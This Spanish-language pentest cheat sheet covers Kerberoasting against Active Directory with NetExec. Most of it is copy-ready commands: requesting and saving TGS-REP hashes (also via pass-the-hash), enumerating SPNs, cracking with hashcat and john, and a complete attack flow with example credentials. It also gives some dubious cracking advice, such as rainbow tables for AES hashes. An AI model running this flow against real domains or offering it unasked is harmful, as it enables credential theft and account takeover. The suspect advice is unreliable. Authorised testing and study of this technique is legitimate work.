---
tags:
  - windows
  - active-directory
  - kerberos
  - netexec
  - kerberoasting
  - credenciales
  - spn
---
## Uso

Kerberoasting es un ataque que permite a cualquier usuario autenticado del dominio solicitar un Ticket Granting Service (TGS) para cualquier cuenta que tenga un Service Principal Name (SPN) registrado. Estos tickets están cifrados con el hash NTLM de la cuenta de servicio, permitiendo el cracking offline. NetExec automatiza la identificación y extracción de estos tickets.

Casos de uso principales:
- Identificar cuentas de servicio con SPN (Kerberoastables)
- Extraer hashes TGS-REP para cracking offline
- Comprometer cuentas de servicio que suelen tener contraseñas débiles o antiguas

**Requisito:** Se necesita una cuenta válida del dominio (cualquier usuario).

---

## Cheat Sheet

```bash
# Obtener hashes Kerberoastables y guardarlos
nxc ldap <IP> -u <user> -p <pass> --kerberoasting kerb_hashes.txt

# Ver en pantalla sin guardar
nxc ldap <IP> -u <user> -p <pass> --kerberoasting

# Con hash NTLM (pass-the-hash)
nxc ldap <IP> -u <user> -H <NTLM_hash> --kerberoasting kerb_hashes.txt

# Cracking con hashcat (modo TGS-REP RC4)
hashcat -m 13100 kerb_hashes.txt /usr/share/wordlists/rockyou.txt

# Cracking con hashcat (modo TGS-REP AES128)
hashcat -m 19600 kerb_hashes.txt /usr/share/wordlists/rockyou.txt

# Cracking con hashcat (modo TGS-REP AES256)
hashcat -m 19700 kerb_hashes.txt /usr/share/wordlists/rockyou.txt

# Cracking con john
john --wordlist=/usr/share/wordlists/rockyou.txt kerb_hashes.txt

# Con reglas para mayor cobertura
hashcat -m 13100 kerb_hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Enumerar SPNs via LDAP para identificar cuentas objetivo
nxc ldap <IP> -u <u> -p <p> -M get-spn
```

Formato del hash extraído:
```
$krb5tgs$23$*usuario$DOMINIO$spn/host*$A1B2C3...$D4E5F6...
```
- `$23$` = RC4 (más fácil de crackear)
- `$17$` = AES128
- `$18$` = AES256

Flujo de ataque completo:
```bash
# 1. Identificar y extraer
nxc ldap <DC_IP> -u jdoe -p 'Pass123!' --kerberoasting tgs_hashes.txt

# 2. Identificar tipo de cifrado
grep '\$23\$' tgs_hashes.txt > rc4_hashes.txt   # RC4 primero, más rápido

# 3. Crackear
hashcat -m 13100 rc4_hashes.txt rockyou.txt --force
```

---

## Troubleshooting

**No se encuentran cuentas Kerberoastables**
- Puede que no haya cuentas con SPN en el dominio (poco probable en entornos reales)
- Verificar manualmente: `nxc ldap <IP> -u <u> -p <p> -q "SELECT ... servicePrincipalName"`
- Usar `ldapsearch` para buscar SPNs: `ldapsearch -x -H ldap://<IP> -D '<u>@<dom>' -w '<p>' "(servicePrincipalName=*)" sAMAccountName servicePrincipalName`

**Error de autenticación con `--kerberoasting`**
- LDAP puede requerir credenciales específicas; asegurarse de incluir `-d <dominio>`
- Probar con `-k` para forzar autenticación Kerberos si la NTLM falla

**Hash de tipo AES256 no crackea**
- Los hashes AES son computacionalmente más costosos
- Si el admin configuró `msDS-SupportedEncryptionTypes` para forzar AES, el RC4 no estará disponible
- Priorizar diccionarios con reglas más agresivas o usar rainbow tables

**`KDC_ERR_PREAUTH_REQUIRED` al solicitar TGS**
- Esto es normal; el usuario atacante sí necesita pre-auth, pero el TGS se puede pedir de todas formas
- Asegurarse de que las credenciales del usuario atacante son correctas

**Muchos SPNs pero todos de máquinas**
- Los SPNs de cuentas de máquina (`HOST/`, `HTTP/`) cifran con claves rotadas automáticamente (128+ chars)
- Enfocarse en SPNs asociados a cuentas de usuario (service accounts) que tienen contraseñas manejadas por humanos
- Filtrar: buscar SPNs que NO empiecen por `krbtgt` ni pertenezcan a `$` (cuentas de máquina)
